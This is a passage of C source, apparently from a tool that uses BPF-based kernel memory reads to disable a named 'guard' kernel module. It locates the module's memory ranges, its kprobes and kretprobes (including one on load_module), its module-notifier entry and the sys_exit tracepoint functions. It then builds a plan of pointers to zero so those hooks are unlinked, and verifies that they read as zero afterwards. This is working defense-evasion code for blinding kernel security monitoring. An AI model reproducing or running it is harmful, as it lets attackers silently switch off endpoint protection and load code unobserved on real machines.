    hd_log(ctx, "BTF: %u types; module.mem stride=%u elems=%u; "
           "kprobe pre=%u post=%u hlist=%u; kret handler=%u/%u; "
           "bnh head=%u; tp funcs=%u",
           b->ntypes, ctx->layout_cache.module_mem_stride,
           ctx->layout_cache.module_mem_elems,
           ctx->layout_cache.off_kprobe_pre, ctx->layout_cache.off_kprobe_post,
           ctx->layout_cache.off_kprobe_hlist,
           ctx->layout_cache.off_kretprobe_handler,
           ctx->layout_cache.off_kretprobe_entry,
           ctx->layout_cache.off_blocking_head,
           ctx->layout_cache.off_tracepoint_funcs);
    return 0;

fail:
    hd_close(ctx);
    return -1;
}

void hd_set_log(struct hd_ctx *ctx, hd_log_fn fn, void *opaque)
{
    if (!ctx)
        return;
    ctx->log_fn = fn;
    ctx->log_opaque = opaque;
}

void hd_close(struct hd_ctx *ctx)
{
    struct hd_btf *b;

    if (!ctx)
        return;
    if (ctx->map_fd >= 0)
        close(ctx->map_fd);
    if (ctx->prog_fd >= 0)
        close(ctx->prog_fd);
    b = (struct hd_btf *)ctx->btf;
    if (b) {
        free(b->offs);
        free(b->buf);
        free(b);
    }
    memset(ctx, 0, sizeof *ctx);
    ctx->map_fd = -1;
    ctx->prog_fd = -1;
}

int hd_lookup(struct hd_ctx *ctx, const char *name, uint64_t *addr)
{
    return bpf_lookup_addr(ctx, name, addr, NULL);
}

/* ---------------- structural discovery ---------------- */

static int add_target_flags(struct hd_targets *t, uint64_t addr,
                            const char *what, uint32_t flags)
{
    int i;

    if (!addr || !ptr_canonical(addr))
        return -1;
    for (i = 0; i < t->count; i++) {
        if (t->v[i].addr == addr) {
            t->v[i].flags |= flags;
            return 0;
        }
    }
    if (t->count >= HD_MAX_TARGETS)
        return -1;
    t->v[t->count].addr = addr;
    t->v[t->count].flags = flags;
    snprintf(t->v[t->count].what, sizeof t->v[t->count].what, "%s", what);
    t->count++;
    return 0;
}

static int add_target(struct hd_targets *t, uint64_t addr, const char *what)
{
    return add_target_flags(t, addr, what, 0);
}

static int walk_modules(struct hd_ctx *ctx, const char *guard_name,
                        struct hd_targets *out, char *err, size_t errlen)
{
    uint64_t head = out->modules_head;
    uint64_t cur = 0;
    int steps = 0, found = 0;
    uint32_t i;

    if (hd_read64(ctx, head + out->off_list_next, &cur) != 0 || !cur) {
        set_err(err, errlen, "cannot read modules list head");
        return -1;
    }
    while (cur != head && steps++ < HD_MODULE_WALK_MAX) {
        uint64_t node = cur;
        uint64_t base = node - out->off_module_list;
        char name[64];

        if (!ptr_canonical(node)) {
            set_err(err, errlen, "non-canonical modules list node %#llx",
                    (unsigned long long)node);
            return -1;
        }
        memset(name, 0, sizeof name);
        if (hd_read_cstr(ctx, base + out->off_module_name, name,
                         sizeof name) >= 0 && name[0]) {
            if (!strcmp(name, guard_name)) {
                found = 1;
                if (out->module_layout_legacy) {
                    uint32_t loffs[2];
                    uint32_t li;

                    loffs[0] = out->off_module_core_layout;
                    loffs[1] = out->off_module_init_layout;
                    for (li = 0; li < 2; li++) {
                        uint64_t lp, mbase = 0;
                        uint32_t msize = 0;

                        if (!loffs[li])
                            continue;
                        lp = base + loffs[li];
                        if (hd_read64(ctx,
                                      lp + out->off_module_layout_base,
                                      &mbase) != 0 ||
                            hd_read32(ctx,
                                      lp + out->off_module_layout_size,
                                      &msize) != 0) {
                            set_err(err, errlen,
                                    "read %s layout[%u] failed",
                                    guard_name, li);
                            return -1;
                        }
                        if (mbase && msize) {
                            add_range(out, mbase, msize);
                            if (li == 0) {
                                out->guard_text_base = mbase;
                                out->guard_text_size = msize;
                            }
                        }
                    }
                } else {
                    for (i = 0; i < out->module_mem_elems; i++) {
                        uint64_t mp = base + out->off_module_mem +
                                      (uint64_t)i * out->module_mem_stride;
                        uint64_t mbase = 0;
                        uint32_t msize = 0;

                        if (hd_read64(ctx, mp + out->off_module_memory_base,
                                      &mbase) != 0 ||
                            hd_read32(ctx, mp + out->off_module_memory_size,
                                      &msize) != 0) {
                            set_err(err, errlen, "read %s mem[%u] failed",
                                    guard_name, i);
                            return -1;
                        }
                        if (mbase && msize) {
                            add_range(out, mbase, msize);
                            if (i == 0) {
                                out->guard_text_base = mbase;
                                out->guard_text_size = msize;
                            } else if (i == 1) {
                                out->guard_data_base = mbase;
                                out->guard_data_size = msize;
                            }
                        }
                    }
                }
                hd_log(ctx, "guard module '%s' base=%#llx text=%#llx+%#llx "
                       "data=%#llx+%#llx ranges=%d",
                       guard_name, (unsigned long long)base,
                       (unsigned long long)out->guard_text_base,
                       (unsigned long long)out->guard_text_size,
                       (unsigned long long)out->guard_data_base,
                       (unsigned long long)out->guard_data_size,
                       out->guard_ranges);
            }
        }
        if (hd_read64(ctx, node + out->off_list_next, &cur) != 0) {
            set_err(err, errlen, "modules list next read failed");
            return -1;
        }
    }
    if (!found) {
        set_err(err, errlen, "guard module '%s' not in modules list (%d entries)",
                guard_name, steps);
        return -1;
    }
    return out->guard_ranges ? 0 : -1;
}

static void hook_label(struct hd_ctx *ctx, uint64_t kp, uint32_t off_sym,
                       uint64_t hook_addr, char *out, size_t outlen)
{
    uint64_t sp = 0;
    char sym[40];

    sym[0] = 0;
    if (off_sym &&
        hd_read64(ctx, kp + off_sym, &sp) == 0 && sp &&
        ptr_canonical(sp)) {
        (void)hd_read_cstr(ctx, sp, sym, sizeof sym);
    }
    if (!sym[0])
        snprintf(sym, sizeof sym, "addr_%llx", (unsigned long long)hook_addr);
    snprintf(out, outlen, "%.*s", (int)(outlen ? outlen - 1 : 0), sym);
}

static int visit_kprobe(struct hd_ctx *ctx, struct hd_targets *out,
                        uint64_t kp, unsigned options, char *err,
                        size_t errlen)
{
    uint64_t pre = 0, post = 0, hooked = 0;
    uint64_t kret_base, rhandler = 0, rentry = 0;
    int kp_guard, pre_guard, post_guard, ret_guard = 0, is_ret = 0;
    int owned;

    if (!ptr_canonical(kp))
        return 0;
    if (hd_read64(ctx, kp + out->off_kprobe_pre, &pre) != 0 ||
        hd_read64(ctx, kp + out->off_kprobe_post, &post) != 0)
        return 0;
    (void)hd_read64(ctx, kp + out->off_kprobe_addr, &hooked);
    kp_guard = range_contains(out, kp);
    pre_guard = pre && range_contains(out, pre);
    post_guard = post && range_contains(out, post);

    kret_base = kp - out->off_kretprobe_kp;
    if (out->pre_handler_kretprobe) {
        is_ret = (pre == out->pre_handler_kretprobe);
    } else {
        is_ret = 1;
    }
    if (is_ret) {
        (void)hd_read64(ctx, kret_base + out->off_kretprobe_handler,
                        &rhandler);
        (void)hd_read64(ctx, kret_base + out->off_kretprobe_entry, &rentry);
        ret_guard = (rhandler && range_contains(out, rhandler)) ||
                    (rentry && range_contains(out, rentry));
        if (!out->pre_handler_kretprobe && !ret_guard)
            is_ret = 0;
    }
    owned = kp_guard || pre_guard || post_guard || ret_guard;
    if (options & HD_OPT_LOG_ALL_PROBES) {
        char sym[HD_WHAT_LEN - 12];

        hook_label(ctx, kp, out->off_kprobe_symbol_name, hooked, sym,
                   sizeof sym);
        hd_log(ctx, "probe node=%#llx hook=%#llx (%s) pre=%#llx post=%#llx "
               "ret=%d handler=%#llx entry=%#llx owned=%d",
               (unsigned long long)kp, (unsigned long long)hooked, sym,
               (unsigned long long)pre, (unsigned long long)post, is_ret,
               (unsigned long long)rhandler, (unsigned long long)rentry,
               owned);
    }
    if (owned && (pre || post || ret_guard)) {
        char sym[HD_WHAT_LEN - 12];
        char what[HD_WHAT_LEN];

        hook_label(ctx, kp, out->off_kprobe_symbol_name, hooked, sym,
                   sizeof sym);
        hd_log(ctx, "kprobe kp=%#llx hook=%#llx (%s) pre=%#llx post=%#llx "
               "ret=%d handler=%#llx entry=%#llx owned[kp=%d pre=%d post=%d "
               "ret=%d]", (unsigned long long)kp, (unsigned long long)hooked,
               sym, (unsigned long long)pre, (unsigned long long)post,
               is_ret, (unsigned long long)rhandler,
               (unsigned long long)rentry, kp_guard, pre_guard, post_guard,
               ret_guard);
        {
            const uint32_t gate =
                    ((out->load_module_addr && hooked == out->load_module_addr) ||
                     strcmp(sym, "load_module") == 0)
                        ? HD_TGT_LOAD_GATE
                        : 0;

            if (pre) {
                snprintf(what, sizeof what, "kp_pre:%.*s",
                         (int)sizeof what - 8, sym);
                if (add_target_flags(out, kp + out->off_kprobe_pre, what,
                                     gate) != 0) {
                    set_err(err, errlen, "target table overflow");
                    return -1;
                }
            }
            if (post && (post_guard || kp_guard)) {
                snprintf(what, sizeof what, "kp_post:%.*s",
                         (int)sizeof what - 9, sym);
                if (add_target_flags(out, kp + out->off_kprobe_post, what,
                                     gate) != 0) {
                    set_err(err, errlen, "target table overflow");
                    return -1;
                }
            }
        }
        out->guard_kprobes++;
        if (is_ret || ret_guard)
            out->guard_retprobes++;
    }
    return 0;
}

static int sweep_kprobes(struct hd_ctx *ctx, struct hd_targets *out,
                         unsigned options, char *err, size_t errlen)
{
    uint32_t b;
    int total = 0, children = 0;

    for (b = 0; b < HD_KPROBE_TABLE_BUCKETS; b++) {
        uint64_t node = 0;

        if (hd_read64(ctx, out->kprobe_table + (uint64_t)b * 8, &node) != 0)
            continue;
        while (node && total < HD_KPROBE_WALK_MAX) {
            uint64_t next_node = 0, kp, head, entry;
            int csteps = 0;

            total++;
            if (!ptr_canonical(node))
                break;
            if (hd_read64(ctx, node + out->off_hlist_next, &next_node) != 0)
                break;
            kp = node - out->off_kprobe_hlist;
            if (visit_kprobe(ctx, out, kp, options, err, errlen) != 0)
                return -1;

            /* Aggregated probes: the bucket entry is an aggregator whose
             * list holds every kprobe registered on the same address
             * (e.g. the guard's load_module kprobe + kretprobe).  A plain
             * kprobe's empty list head points to itself, so the loop ends
             * immediately. */
            head = kp + out->off_kprobe_list;
            entry = 0;
            if (hd_read64(ctx, head + out->off_list_next, &entry) != 0)
                entry = 0;
            while (entry && entry != head && csteps++ < 256) {
                uint64_t next_entry = 0;
                uint64_t child_kp;

                if (!ptr_canonical(entry))
                    break;
                if (hd_read64(ctx, entry + out->off_list_next,
                              &next_entry) != 0)
                    break;
                child_kp = entry - out->off_kprobe_list;
                if (visit_kprobe(ctx, out, child_kp, options, err,
                                 errlen) != 0)
                    return -1;
                children++;
                entry = next_entry;
            }
            node = next_node;
        }
    }
    hd_log(ctx, "kprobe sweep: %d bucket nodes, %d aggregated children, "
           "guard kprobes=%d (retprobes=%d)", total, children,
           out->guard_kprobes, out->guard_retprobes);
    if (out->guard_kprobes == 0) {
        set_err(err, errlen, "no guard-owned kprobes found in kprobe_table");
        return -1;
    }
    return 0;
}

static int unlink_notifier(struct hd_ctx *ctx, struct hd_targets *out,
                           char *err, size_t errlen)
{
    uint64_t nb = 0, prev_link;
    int steps = 0;

    if (hd_read64(ctx, out->module_notify_list + out->off_blocking_head,
                  &nb) != 0) {
        set_err(err, errlen, "cannot read module_notify_list head");
        return -1;
    }
    prev_link = out->module_notify_list + out->off_blocking_head;
    while (nb && steps++ < HD_NOTIFIER_WALK_MAX) {
        uint64_t call = 0, next = 0;
        int is_guard;

        if (!ptr_canonical(nb))
            break;
        if (hd_read64(ctx, nb + out->off_notifier_call, &call) != 0 ||
            hd_read64(ctx, nb + out->off_notifier_next, &next) != 0)
            break;
        is_guard = range_contains(out, nb) || (call && range_contains(out, call));
        if (is_guard) {
            hd_log(ctx, "notifier guard node=%#llx call=%#llx prev_link=%#llx "
                   "next=%#llx%s", (unsigned long long)nb,
                   (unsigned long long)call, (unsigned long long)prev_link,
                   (unsigned long long)next, next ? " (non-tail!)" : " (tail)");
            if (add_target_flags(out, prev_link, "nb_unlink",
                                 HD_TGT_LOAD_GATE) != 0) {
                set_err(err, errlen, "target table overflow");
                return -1;
            }
            out->guard_notifiers++;
        }
        prev_link = nb + out->off_notifier_next;
        nb = next;
    }
    hd_log(ctx, "notifier chain: walked=%d guard=%d", steps,
           out->guard_notifiers);
    if (!out->guard_notifiers) {
        set_err(err, errlen, "no guard notifier in module_notify_list (%d walked)",
                steps);
        return -1;
    }
    return 0;
}

int hd_discover(struct hd_ctx *ctx, const char *module_name, unsigned options,
                struct hd_targets *out, char *err, size_t errlen)
{
    struct hd_targets L;
    int rc;

    if (!ctx || !module_name || !module_name[0] || !out) {
        set_err(err, errlen, "invalid arguments");
        return -1;
    }
    memset(out, 0, sizeof *out);
    L = ctx->layout_cache;
    out->off_module_list = L.off_module_list;
    out->off_module_name = L.off_module_name;
    out->off_module_mem = L.off_module_mem;
    out->module_mem_elems = L.module_mem_elems;
    out->module_mem_stride = L.module_mem_stride;
    out->off_module_memory_base = L.off_module_memory_base;
    out->off_module_memory_size = L.off_module_memory_size;
    out->module_layout_legacy = L.module_layout_legacy;
    out->off_module_core_layout = L.off_module_core_layout;
    out->off_module_init_layout = L.off_module_init_layout;
    out->off_module_layout_base = L.off_module_layout_base;
    out->off_module_layout_size = L.off_module_layout_size;
    out->off_kprobe_hlist = L.off_kprobe_hlist;
    out->off_kprobe_list = L.off_kprobe_list;
    out->off_kprobe_addr = L.off_kprobe_addr;
    out->off_kprobe_symbol_name = L.off_kprobe_symbol_name;
    out->off_kprobe_pre = L.off_kprobe_pre;
    out->off_kprobe_post = L.off_kprobe_post;
    out->off_kretprobe_kp = L.off_kretprobe_kp;
    out->off_kretprobe_handler = L.off_kretprobe_handler;
    out->off_kretprobe_entry = L.off_kretprobe_entry;
    out->off_hlist_next = L.off_hlist_next;
    out->off_list_next = L.off_list_next;
    out->off_notifier_call = L.off_notifier_call;
    out->off_notifier_next = L.off_notifier_next;
    out->off_blocking_head = L.off_blocking_head;
    out->off_tracepoint_funcs = L.off_tracepoint_funcs;
    out->btf_ok = L.btf_ok;

    rc = hd_lookup(ctx, "modules", &out->modules_head);
    if (rc != 0 || !out->modules_head) {
        set_err(err, errlen, "kallsyms modules: rc=%d", rc);
        return -1;
    }
    rc = hd_lookup(ctx, "kprobe_table", &out->kprobe_table);
    if (rc != 0 || !out->kprobe_table) {
        set_err(err, errlen, "kallsyms kprobe_table: rc=%d", rc);
        return -1;
    }
    rc = hd_lookup(ctx, "module_notify_list", &out->module_notify_list);
    if (rc != 0 || !out->module_notify_list) {
        set_err(err, errlen, "kallsyms module_notify_list: rc=%d", rc);
        return -1;
    }
    rc = hd_lookup(ctx, "pre_handler_kretprobe",
                   &out->pre_handler_kretprobe);
    if (rc != 0 || !out->pre_handler_kretprobe) {
        hd_log(ctx, "pre_handler_kretprobe lookup rc=%d; inspecting every node",
               rc);
        out->pre_handler_kretprobe = 0;
    }
    rc = hd_lookup(ctx, "load_module", &out->load_module_addr);
    if (rc != 0)
        out->load_module_addr = 0;
    hd_log(ctx, "symbols: modules=%#llx kprobe_table=%#llx "
           "module_notify_list=%#llx pre_handler_kretprobe=%#llx "
           "load_module=%#llx",
           (unsigned long long)out->modules_head,
           (unsigned long long)out->kprobe_table,
           (unsigned long long)out->module_notify_list,
           (unsigned long long)out->pre_handler_kretprobe,
           (unsigned long long)out->load_module_addr);

    if (walk_modules(ctx, module_name, out, err, errlen) != 0)
        return -1;
    if (sweep_kprobes(ctx, out, options, err, errlen) != 0)
        return -1;
    if (unlink_notifier(ctx, out, err, errlen) != 0)
        return -1;

    if (options & HD_OPT_TRACEPOINT_SYS_EXIT) {
        uint64_t tp = 0, funcs = 0;

        rc = hd_lookup(ctx, "__tracepoint_sys_exit", &tp);
        if (rc != 0 || !tp) {
            set_err(err, errlen, "kallsyms __tracepoint_sys_exit: rc=%d", rc);
            return -1;
        }
        if (hd_read64(ctx, tp + out->off_tracepoint_funcs, &funcs) != 0) {
            set_err(err, errlen, "cannot read __tracepoint_sys_exit.funcs");
            return -1;
        }
        if (funcs) {
            if (add_target(out, tp + out->off_tracepoint_funcs,
                           "tp_sys_exit_funcs") != 0) {
                set_err(err, errlen, "target table overflow");
                return -1;
            }
            out->tracepoints++;
        }
        hd_log(ctx, "__tracepoint_sys_exit=%#llx funcs=%#llx -> %d target(s)",
               (unsigned long long)tp, (unsigned long long)funcs,
               out->tracepoints);
    }

    hd_log(ctx, "plan: %d zero target(s) (kprobes=%d retprobes=%d "
           "notifier_links=%d tracepoints=%d)", out->count,
           out->guard_kprobes, out->guard_retprobes, out->guard_notifiers,
           out->tracepoints);
    if (!out->count) {
        set_err(err, errlen, "empty zero-target plan");
        return -1;
    }
    return 0;
}

int hd_verify_zero(struct hd_ctx *ctx, const struct hd_targets *targets,
                   int *bad)
{
    int i, nbad = 0;

    if (!ctx || !targets) {
        if (bad)
            *bad = 1;
        return -1;
    }
    for (i = 0; i < targets->count; i++) {
        uint64_t v = 0;

        if (hd_read64(ctx, targets->v[i].addr, &v) != 0 || v != 0) {
            hd_log(ctx, "verify FAIL [%d] %s @ %#llx read=%#llx", i,
                   targets->v[i].what, (unsigned long long)targets->v[i].addr,
                   (unsigned long long)v);
            nbad++;
        } else {
            hd_log(ctx, "verify ok   [%d] %s @ %#llx", i, targets->v[i].what,
                   (unsigned long long)targets->v[i].addr);
        }
    }
    if (bad)
        *bad = nbad;
    return nbad == 0 ? 0 : -1;
}
